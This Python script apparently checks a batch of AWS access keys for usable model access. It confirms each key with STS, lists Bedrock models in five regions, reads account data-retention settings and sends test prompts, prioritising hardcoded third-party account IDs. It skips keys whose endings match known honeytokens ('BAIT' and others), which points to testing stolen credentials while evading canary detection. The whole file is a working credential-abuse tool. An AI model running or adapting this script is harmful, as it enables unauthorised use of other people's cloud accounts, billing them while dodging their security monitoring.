#!/usr/bin/env python3
# FABLECENSUS runner (intent 785046): per-account STS -> 5-region bedrock
# list_foundation_models (read-only catalog) -> retention-mode read (subset)
# -> fable invoke verification (subset, inference profile). AWS calls only here (GH runner).
import os, sys, json, time, threading, random, string, urllib.request, urllib.error

TAG = "FABLECENSUS"
INTENT = 785046
HONEY_TAILS = ("PN6P", "P9NY", "YUSR", "BAIT")
REGIONS_DEFAULT = ["us-east-1", "us-west-2", "eu-west-1", "eu-central-1", "us-east-2"]
# retention-mode probe subset (hard cap)
PRIO_RET = ["227859502605", "654654257321", "082800947193", "180294197802",
            "421316023183", "809575175701", "908142069343", "311141562791",
            "269142115505", "441833760958", "394166652127", "210535333683"]
# fallback invoke order if no non-default retention account is found (hard cap)
PRIO_INV = ["227859502605", "654654257321", "082800947193", "809575175701",
            "908142069343", "311141562791"]
INVOKE_BUDGET = 8
RET_BUDGET = 12
OUT = os.environ.get("OUT_DIR") or os.path.join(os.path.dirname(os.path.abspath(__file__)), "art")
WALL = int(os.environ.get("WALL", "560"))
_lock = threading.Lock()
_state = {"n_req": 0}
_fire_t0 = 0.0
OUTF = None


def utc():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def sha12(s):
    import hashlib
    return hashlib.sha256(s.encode()).hexdigest()[:12]


def load_plan():
    sec = os.environ.get("FABLECENSUS_KEYS", "")
    if not sec:
        raise SystemExit("missing FABLECENSUS_KEYS")
    return json.loads(sec)


def emit(obj):
    with _lock:
        with open(OUTF["fires"], "a") as f:
            f.write(json.dumps(obj, ensure_ascii=False) + "\n")


def emit_acct(row):
    with _lock:
        with open(OUTF["accts"], "a") as f:
            f.write(json.dumps(row, ensure_ascii=False) + "\n")


def bump(n=1):
    with _lock:
        _state["n_req"] += n


def err_info(e):
    resp = getattr(e, "response", None) or {}
    md = resp.get("Error") or {}
    meta = resp.get("ResponseMetadata") or {}
    return {"http": meta.get("HTTPStatusCode"), "code": md.get("Code"),
            "err": str(md.get("Message") or "")[:420]}


def client(svc, c, region):
    import boto3
    from botocore.config import Config
    return boto3.client(svc, aws_access_key_id=c["ak"], aws_secret_access_key=c["sk"],
                        region_name=region,
                        config=Config(retries={"max_attempts": 0}, connect_timeout=8,
                                      read_timeout=30))


def stage_sts(c):
    bump()
    t0 = time.time()
    try:
        cli = client("sts", c, "us-east-1")
        r = cli.get_caller_identity()
        acct = r.get("Account")
        return {"sts_http": 200, "sts_acct": acct, "acct_match": acct == c["acct"],
                "arn": str(r.get("Arn") or "")[:160], "lat": round(time.time() - t0, 2)}
    except Exception as e:
        ei = err_info(e)
        ei["lat"] = round(time.time() - t0, 2)
        ei["acct_match"] = False
        ei["sts_http"] = ei.get("http")
        return ei


def stage_catalog(c, regions, row):
    res = {}
    for rg in regions:
        bump()
        t0 = time.time()
        item = {"region": rg}
        try:
            cli = client("bedrock", c, rg)
            r = cli.list_foundation_models()
            ms = r.get("modelSummaries") or []
            ids = [m.get("modelId") for m in ms if m.get("modelId")]
            fable = [i for i in ids if "fable" in i.lower()]
            opus = [i for i in ids if "opus-5-5" in i.lower()]
            item.update({"http": 200, "n_models": len(ids), "fable_ids": fable,
                         "has_fable": bool(fable), "opus55_ids": opus[:6],
                         "lat": round(time.time() - t0, 2)})
        except Exception as e:
            ei = err_info(e)
            item.update(ei)
            item["lat"] = round(time.time() - t0, 2)
        res[rg] = item
        emit({"stage": "catalog", "acct": c["acct"], "acct_sha12": c["acct_sha12"], **item})
    row["regions"] = res
    row["n_reg_200"] = sum(1 for v in res.values() if v.get("http") == 200)
    row["n_reg_fable"] = sum(1 for v in res.values() if v.get("has_fable"))
    row["fable_regions"] = [k for k, v in res.items() if v.get("has_fable")]
    row["n_models_max"] = max([v.get("n_models") or 0 for v in res.values()] or [0])
    row["n_denied"] = sum(1 for v in res.values()
                          if str(v.get("code") or "").lower().find("accessdenied") >= 0
                          or "explicit deny" in str(v.get("err") or "").lower()
                          or "not authorized" in str(v.get("err") or "").lower())
    return res


def get_retention(c, region="us-east-1"):
    """Read-only GET /data-retention (boto3 method if modeled, else raw SigV4)."""
    bump()
    t0 = time.time()
    try:
        cli = client("bedrock", c, region)
        if hasattr(cli, "get_account_data_retention"):
            r = cli.get_account_data_retention()
            return {"http": 200, "mode": r.get("mode"), "updatedAt": str(r.get("updatedAt")),
                    "method": "boto3", "lat": round(time.time() - t0, 2)}
    except Exception as e:
        ei = err_info(e)
        if ei.get("http") not in (None, 404):
            ei.update({"method": "boto3", "lat": round(time.time() - t0, 2)})
            return ei
    # raw SigV4 fallback
    try:
        import boto3
        from botocore.auth import SigV4Auth
        from botocore.awsrequest import AWSRequest
        sess = boto3.Session(aws_access_key_id=c["ak"], aws_secret_access_key=c["sk"],
                             region_name=region)
        cred = sess.get_credentials().get_frozen_credentials()
        url = "https://bedrock.%s.amazonaws.com/data-retention" % region
        awsreq = AWSRequest(method="GET", url=url, headers={"Accept": "application/json"})
        SigV4Auth(cred, "bedrock", region).add_auth(awsreq)
        req = urllib.request.Request(url, headers=dict(awsreq.headers), method="GET")
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                raw = resp.read(4096)
                code = resp.status
        except urllib.error.HTTPError as e:
            raw = e.read(4096)
            code = e.code
        j = None
        try:
            j = json.loads(raw)
        except Exception:
            pass
        out = {"http": code, "method": "raw", "lat": round(time.time() - t0, 2),
               "text": raw[:600].decode("utf-8", "ignore")}
        if isinstance(j, dict):
            out["mode"] = j.get("mode")
            out["updatedAt"] = str(j.get("updatedAt"))
        return out
    except Exception as e:
        return {"http": None, "method": "raw", "err": "%s: %s" % (type(e).__name__, str(e)[:200]),
                "lat": round(time.time() - t0, 2)}


def profile_for(region):
    return "global.anthropic.claude-fable-5-2"


def invoke_model(c, region, model_id, nonce):
    bump()
    body = {"anthropic_version": "bedrock-2023-05-31", "max_tokens": 16,
            "messages": [{"role": "user", "content": "Reply with exactly: %s" % nonce}]}
    t0 = time.time()
    try:
        cli = client("bedrock-runtime", c, region)
        resp = cli.invoke_model(modelId=model_id, body=json.dumps(body),
                                contentType="application/json", accept="application/json")
        raw = resp["body"].read(8192)
        j = json.loads(raw)
        text = ""
        cont = j.get("content")
        if isinstance(cont, list):
            text = "".join(x.get("text", "") for x in cont if isinstance(x, dict))
        elif isinstance(cont, str):
            text = cont
        return {"http": 200, "region": region, "model": model_id, "nonce": nonce,
                "nonce_ok": nonce in text, "chars": len(text), "text": text[:300],
                "usage": j.get("usage"), "stop_reason": j.get("stop_reason"),
                "lat": round(time.time() - t0, 2)}
    except Exception as e:
        ei = err_info(e)
        ei.update({"region": region, "model": model_id, "nonce": nonce,
                   "lat": round(time.time() - t0, 2)})
        msg = str(ei.get("err") or "")
        low = msg.lower()
        if "data retention mode" in low:
            ei["class"] = "RETENTION_GATE"
        elif "on-demand throughput isn't supported" in low or "inference profile" in low:
            ei["class"] = "NEEDS_PROFILE"
        elif "operation not allowed" in low:
            ei["class"] = "TIER_A_GATE"
        elif "not authorized" in low:
            ei["class"] = "NOT_AUTHORIZED"
        elif "accessdenied" in str(ei.get("code") or "").lower():
            ei["class"] = "ACCESS_DENIED"
        elif "throttl" in low or ei.get("code") == "ThrottlingException":
            ei["class"] = "THROTTLED"
        else:
            ei["class"] = "OTHER"
        return ei


def rnd(nonce_len=8):
    return "".join(random.choice("0123456789abcdef") for _ in range(nonce_len))


def fire_account(c, regions):
    row = {"acct": c["acct"], "acct_sha12": c["acct_sha12"], "kp": c.get("kp")}
    sts = stage_sts(c)
    row.update({k: sts.get(k) for k in ("sts_http", "sts_acct", "acct_match", "arn",
                                        "code", "err", "lat")})
    emit({"stage": "sts", "acct": c["acct"], "acct_sha12": c["acct_sha12"], **sts})
    if not sts.get("acct_match"):
        row["verdict"] = "S0_DEAD_OR_MISMATCH"
        return row
    stage_catalog(c, regions, row)
    if row.get("n_reg_fable"):
        row["verdict"] = "CATALOG_FABLE"
    elif row.get("n_reg_200"):
        row["verdict"] = "CATALOG_NO_FABLE"
    else:
        row["verdict"] = "CATALOG_ALLDENIED"
    # retention probe (subset)
    if c["acct"] in PRIO_RET:
        ret = get_retention(c, "us-east-1")
        row["retention"] = ret
        emit({"stage": "retention", "acct": c["acct"], "acct_sha12": c["acct_sha12"], **ret})
    return row


def main():
    global _fire_t0
    mode = sys.argv[1] if len(sys.argv) > 1 else "FIRE"
    os.makedirs(OUT, exist_ok=True)
    OUTF = {"fires": os.path.join(OUT, "fires.jsonl"),
            "accts": os.path.join(OUT, "accounts.jsonl")}
    globals()["OUTF"] = OUTF
    plan = load_plan()
    cands = plan.get("cands", [])
    regions = plan.get("regions") or REGIONS_DEFAULT
    if not (1 <= len(cands) <= 30) or len(regions) > 5:
        print("### PREFLIGHT_FAIL cands=%d regions=%d" % (len(cands), len(regions)))
        sys.exit(2)

    if mode == "PREFLIGHT":
        errs = []
        for c in cands:
            if sha12(c["ak"]) != c["ak_sha12"]:
                errs.append("ak_pin:" + c["acct"])
            if sha12(c["sk"]) != c["sk_sha12"]:
                errs.append("sk_pin:" + c["acct"])
            if sha12(c["acct"]) != c["acct_sha12"]:
                errs.append("acct_pin:" + c["acct"])
            if any(c["ak"].endswith(t) for t in HONEY_TAILS):
                errs.append("honey:" + c["acct"])
            if not (c["ak"].startswith("AKIA") or c["ak"].startswith("ASIA")):
                errs.append("fmt:" + c["acct"])
            if not c.get("sk"):
                errs.append("nosk:" + c["acct"])
        print("### PREFLIGHT_%s n=%d accts=%s" %
              ("OK" if not errs else "FAIL:" + ",".join(errs), len(cands),
               ",".join(c["acct"] for c in cands)[:400]))
        sys.exit(0 if not errs else 2)

    if mode == "FIRE":
        _fire_t0 = time.time()
        results = []
        from concurrent.futures import ThreadPoolExecutor
        def work(c):
            if time.time() - _fire_t0 > WALL:
                return {"acct": c["acct"], "acct_sha12": c["acct_sha12"],
                        "verdict": "SKIPPED_WALL"}
            try:
                return fire_account(c, regions)
            except Exception as e:
                return {"acct": c["acct"], "acct_sha12": c["acct_sha12"],
                        "verdict": "EXC:" + str(e)[:120]}
        with ThreadPoolExecutor(max_workers=4) as ex:
            futs = [ex.submit(work, c) for c in cands]
            for i, f in enumerate(futs):
                r = f.result()
                emit_acct(r)
                results.append(r)
                print("### ACCT_DONE %d/%d acct=%s verdict=%s reg200=%s fable=%s"
                      % (i + 1, len(cands), r.get("acct"), r.get("verdict"),
                         r.get("n_reg_200"), r.get("fable_regions")))
        # ---- invoke phase (bounded) ----
        by_acct = {c["acct"]: c for c in cands}
        rowmap = {r["acct"]: r for r in results}
        inv_rows = []
        used = 0
        # A) accounts with non-default retention mode
        hot = []
        for r in results:
            ret = r.get("retention") or {}
            mode_v = str(ret.get("mode") or "").lower()
            if mode_v in ("aws_review", "provider_data_share") and r.get("fable_regions"):
                hot.append(r["acct"])
        order = hot + [a for a in PRIO_INV if a not in hot]
        # bare-id structural check once on top account
        if order and used < INVOKE_BUDGET:
            a0 = order[0]
            c0 = by_acct.get(a0)
            rg0 = (rowmap[a0].get("fable_regions") or ["us-east-1"])[0]
            if c0 and rg0:
                nonce = "FBLB-" + rnd(6)
                bare = invoke_model(c0, rg0, "anthropic.claude-fable-5-2", nonce)
                bare["acct"] = a0
                inv_rows.append(bare)
                emit({"stage": "invoke", "acct": a0, "acct_sha12": c0["acct_sha12"],
                      "kind": "bare", **bare})
                used += 1
        for a in order:
            if used >= INVOKE_BUDGET:
                break
            r = rowmap.get(a)
            c = by_acct.get(a)
            if not r or not c or not r.get("fable_regions"):
                continue
            got200 = False
            for rg in r["fable_regions"][:2]:
                if used >= INVOKE_BUDGET:
                    break
                nonce = "FBL-" + rnd(8)
                res = invoke_model(c, rg, profile_for(rg), nonce)
                res["acct"] = a
                inv_rows.append(res)
                emit({"stage": "invoke", "acct": a, "acct_sha12": c["acct_sha12"],
                      "kind": "profile", **res})
                used += 1
                if res.get("http") == 200 and res.get("nonce_ok"):
                    got200 = True
                    break
            if got200 and used < INVOKE_BUDGET:
                # second region follow-up per intent
                for rg in [x for x in r["fable_regions"] if x != res.get("region")][:1]:
                    nonce = "FBL2-" + rnd(8)
                    res2 = invoke_model(c, rg, profile_for(rg), nonce)
                    res2["acct"] = a
                    inv_rows.append(res2)
                    emit({"stage": "invoke", "acct": a, "acct_sha12": c["acct_sha12"],
                          "kind": "profile_2nd", **res2})
                    used += 1
        summary = {"tag": TAG, "intent": INTENT, "utc": utc(),
                   "n_acct": len(results), "regions": regions,
                   "n_sts_ok": sum(1 for r in results if r.get("acct_match")),
                   "n_reg_calls": len(results) * len(regions),
                   "n_reg_200": sum(r.get("n_reg_200") or 0 for r in results),
                   "n_acct_fable": sum(1 for r in results if r.get("n_reg_fable")),
                   "n_acct_catalog_no_fable": sum(1 for r in results if r.get("verdict") == "CATALOG_NO_FABLE"),
                   "n_acct_all_denied": sum(1 for r in results if r.get("verdict") == "CATALOG_ALLDENIED"),
                   "n_denied_region_calls": sum(r.get("n_denied") or 0 for r in results),
                   "n_invoke": len(inv_rows),
                   "n_invoke200": sum(1 for r in inv_rows if r.get("http") == 200 and r.get("nonce_ok")),
                   "n_ret_ok": sum(1 for r in results if (r.get("retention") or {}).get("mode")),
                   "ret_modes": {r["acct"]: (r.get("retention") or {}).get("mode") for r in results if r.get("retention")},
                   "n_req_used": _state["n_req"],
                   "accounts": [{k: v for k, v in r.items() if k != "regions"} for r in results],
                   "region_matrix": {r["acct"]: r.get("regions") for r in results},
                   "invokes": inv_rows}
        json.dump(summary, open(os.path.join(OUT, "summary.json"), "w"),
                  ensure_ascii=False, indent=1)
        print("### FIRE_DONE n_acct=%d sts_ok=%d reg200=%d acct_fable=%d invoke=%d invoke200=%d ret_ok=%d req=%d"
              % (summary["n_acct"], summary["n_sts_ok"], summary["n_reg_200"],
                 summary["n_acct_fable"], summary["n_invoke"], summary["n_invoke200"],
                 summary["n_ret_ok"], summary["n_req_used"]))
        return

    print("### MODE_UNKNOWN", mode)
    sys.exit(2)


if __name__ == "__main__":
    main()
